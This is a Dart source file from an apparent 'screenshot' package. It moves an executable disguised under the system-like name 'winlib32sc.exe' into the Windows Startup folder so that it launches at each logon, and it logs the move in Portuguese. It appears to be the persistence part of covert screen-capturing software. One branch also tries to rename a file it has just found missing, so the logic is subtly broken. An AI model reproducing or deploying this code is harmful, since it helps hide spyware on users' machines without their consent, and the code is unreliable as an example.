import 'dart:io';

import 'package:screenshot/src/enviroment/enviroments.dart';
import 'package:screenshot/src/logger/log_manager.dart';

class Utils {
  static String? get _tempWindows => Enviroments.getTempWindows;
  static String? get _startup => Enviroments.getStartupPath;
  static final String _fileName = 'winlib32sc.exe';
  static File? _fileMove;

  static Future<void> autoMoveExecutable() async {
    if (_tempWindows != null) {
      final Directory tempWindows = Directory(_tempWindows!);

      try {
        if (await tempWindows.exists()) {
          final String currentPath = Directory.current.path;

          final File currentScreenshotFile = File('$currentPath\\$_fileName');
          final File startupScreenshotFile = File('$_startup\\$_fileName');

          if (!await currentScreenshotFile.exists()) {
            final File lib32uvTemp = File('$_tempWindows\\$_fileName');

            if (await lib32uvTemp.exists()) {
              _fileMove = await currentScreenshotFile.rename(
                startupScreenshotFile.path,
              );
              await LogManager.onLog(
                '<screenshot> ${_fileMove?.path} movido!',
                statusError: 'MOVE',
              );
            }
          } else {
            _fileMove = await currentScreenshotFile.rename(
              startupScreenshotFile.path,
            );
          }
        }
      } catch (err) {
        await LogManager.onLog('screenshot: ${err.toString()}');
      }
    }
  }
}
